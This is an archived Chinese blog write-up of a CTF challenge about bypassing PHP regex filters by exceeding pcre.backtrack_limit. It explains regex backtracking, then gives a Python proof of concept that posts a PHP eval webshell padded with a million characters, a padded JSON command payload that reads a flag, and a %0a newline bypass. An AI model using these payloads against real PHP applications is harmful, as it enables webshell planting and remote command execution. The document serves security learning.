---
title: PHP利用pcre回溯次数限制的绕过waf
author: piiick
blog_name: piiick的博客
blog_url: https://piiick.github.io/
source_url: https://piiick.github.io/2024/07/19/PHP%E5%88%A9%E7%94%A8prce%E5%9B%9E%E6%BA%AF%E6%AC%A1%E6%95%B0%E9%99%90%E5%88%B6%E7%9A%84%E7%BB%95%E8%BF%87
published_at: '2024-07-18'
archived_at: '2026-12-29'
category: 10-ctf-writeups
tags: []
summary: 参考p神博客：PHP利用PCRE回溯次数限制绕过某些安全限制 | 离别歌 (leavesongs.com) 参考p神的代码进行分析 12345678<?phpfunction is_php($data){ return preg_match('/<\?.*[(`;?>].*/is',
  $data); }if(!is_p...
license: 版权归原作者所有
content_hash: sha256:d9a9b1a397f35e00dc3067f2839a4a042a9f6462732579ef04d5c082480e5a03
---

> **原文标题**：PHP利用pcre回溯次数限制的绕过waf
> **作者 / 博客**：piiick（[piiick的博客](https://piiick.github.io/)）
> **原文链接**：<https://piiick.github.io/2024/07/19/PHP%E5%88%A9%E7%94%A8prce%E5%9B%9E%E6%BA%AF%E6%AC%A1%E6%95%B0%E9%99%90%E5%88%B6%E7%9A%84%E7%BB%95%E8%BF%87>
> **发布日期**：2024-07-18 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

参考p神博客：[PHP利用PCRE回溯次数限制绕过某些安全限制 | 离别歌 (leavesongs.com)](https://www.leavesongs.com/PENETRATION/use-pcre-backtrack-limit-to-bypass-restrict.html)

参考p神的代码进行分析

```php
<?php
function is_php($data){
    return preg_match('/<\?.*[(`;?>].*/is', $data);
}

if(!is_php($input)) {
     fwrite($f, $input); ...
}
```

对输入内容进行判断，查看是否有被过滤的内容，如果没有则写入文件。

过滤内容大致是不允许写php代码

对此题如何绕过is_php()来写入进项php代码研究

### 对正则表达式的深入理解

常见的正则引擎分为DFA（确定性有限状态自动机）与NFA（非确定性有限状态自动机）

- **DFA:** 从起始状态开始，一个字符一个字符地读取输入串，并根据正则来一步步确定至下一个转移状态，直到匹配不上或走完整个输入
- **NFA：**从起始状态开始，一个字符一个字符地读取输入串，并与正则表达式进行匹配，如果匹配不上，则进行回溯，尝试其他状态

NFA执行存在回溯，性能会比DFA差，但是NFA支持的功能更多。

PHP的PCRE库中就使用了NFA作为正则引擎，所以会存在回溯

---

#### 回溯过程：

利用在线工具对正则回溯进行分析:[嗨正则-正则表达式在线测试与调试工具](https://hiregex.com/)

正则表达式为：

```php
<\?.*[(`;?>].*
```

测试文本为：

```txt
<?php phpinfo();//aaaaa
```

![](./images/01.webp)

点击正则执行步骤

![](./images/02.webp)

我们可以看到最终匹配结果为

```txt
< 匹配 <
\? 匹配 ?
.* 匹配 php phpinfo()
[(`;?>] 匹配 ;
.* 匹配 //aaaaa
```

可以查看每一步匹配的字符

**step1:**

![](./images/03.webp)

**step2:**

![](./images/04.webp)

**step3:**

![](./images/05.webp)

**step4:**

![](./images/06.webp)

**step5:**

![](./images/07.webp)

**step6:**

![](./images/08.webp)

**step7:**

![](./images/09.webp)

**step8:**

![](./images/10.webp)

**step9:**

![](./images/11.webp)

**step10:**

![](./images/12.webp)

**step11:**

![](./images/13.webp)

**step12:**

![](./images/14.webp)

**step13:**

![](./images/15.webp)

**step14:**

![](./images/16.webp)

我们可以发现在step3的时候.*匹配了后面全部字符串，这显然不对

因为后面的 [(`;?>] 还没有匹配

所以在step5处开始回溯

依次吐出一个字符

直到 [(`;?>] 匹配到 ; 回溯结束

.*匹配剩下的字符串，匹配成功

显示红色的表示回溯，一共回溯了8次

---

### 对PHP的pcre.backtrack_limit限制利用

因为回溯会降低服务的性能，大量的回溯则会产生reDOS

所以php为了防止正则表达式的拒绝服务攻击(reDOS)

给pcre设定了回溯次数上限 pcre.backtrack_limit

可以通过 var_dump(ini_get(‘pcre.backtrack_limit’));

来查看当前环境对回溯次数的限制

参考英文版的PHP文档

默认回溯次数为100万，如果回溯次数超过100万那么preg_match会返回false

意思就是匹配失败，意味着我们就可以通过发超长字符串，使得正则匹配失败绕过PHP语言限制

---

**POC**

```python
import requests
from io import BytesIO

files = {
  'file': BytesIO(b'aaa<?php eval($_POST[txt]);//' + b'a' * 1000000)
}

res = requests.post('http://51.158.75.42:8088/index.php', files=files, allow_redirects=False)
print(res.headers)
```

---

### CTF实战：[[FBCTF 2019]rceservice | NSSCTF](https://www.nssctf.cn/problem/1190)

```php
<html>
  <body>
    <h1>Web Adminstration Interface</h1>

<?php

// 将环境变量 'PATH' 设置为 '/home/rceservice/jail'
putenv('PATH=/home/rceservice/jail');

// 检查请求中是否存在 'cmd' 参数
if (isset($_REQUEST['cmd'])) {
    $json = $_REQUEST['cmd'];

    // 检查 'cmd' 参数是否是字符串
    if (!is_string($json)) {
        echo '检测到黑客攻击<br/><br/>';
    }
    // 使用正则表达式匹配潜在的危险命令
    elseif (preg_match('/^.*(alias|bg|bind|break|builtin|case|cd|command|compgen|complete|continue|declare|dirs|disown|echo|enable|eval|exec|exit|export|fc|fg|getopts|hash|help|history|if|jobs|kill|let|local|logout|popd|printf|pushd|pwd|read|readonly|return|set|shift|shopt|source|suspend|test|times|trap|type|typeset|ulimit|umask|unalias|unset|until|wait|while|[\x00-\x1FA-Z0-9!#-\/;-@\[-`|~\x7F]+).*$/', $json)) {
        echo '检测到黑客攻击<br/><br/>';
    }
    else {
        // 尝试运行命令
        echo '尝试运行命令:<br/>';
        // 将 JSON 字符串解码为 PHP 数组
        $cmd = json_decode($json, true)['cmd'];
        if ($cmd !== NULL) {
            // 使用 system() 函数执行命令
            system($cmd);
        } else {
            echo '无效输入';
        }
        echo '<br/><br/>';
    }
}

?>

    <form>
      Enter command as JSON:
      <input name="cmd" />
    </form>
  </body>
</html>
```

可以看到过滤了很多东西

要求JSON命令来输入，就是键值对的方法

---

`putenv('PATH=/home/rceservice/jail');`

将环境变量`PATH`设置为`/home/rceservice/jail`

这意味着任何命令的执行都将仅限于此路径下的可执行文件。

在这种情况下，除非`/home/rceservice/jail`目录中存在`cat`命令，否则默认路径下的`cat`命令将不可用。

通常情况下，`cat`命令在系统的`/bin`目录中，这意味着你需要指定完整路径`/bin/cat`才能执行`cat`命令。

---

推测flag在/home/rceservice/目录下

可以用脚本验证

![](./images/17.webp)

直接拿脚本跑

```python
 import requests

 payload = '{"cmd":"/bin/cat /home/rceservice/flag","test":"' + "a"*(1000000) + '"}'
 res = requests.post("http://node4.anna.nssctf.cn:28528/", data={"cmd":payload})
#print(payload)
 print(res.text)
```

![](./images/18.webp)

---

**其他解法:**

当看到正则中存在^xxx$格式也会用%0a：%0a绕过

```txt
payload:?cmd={%0a"cmd":"/bin/cat /home/rceservice/flag"%0a}
```

![](./images/19.webp)
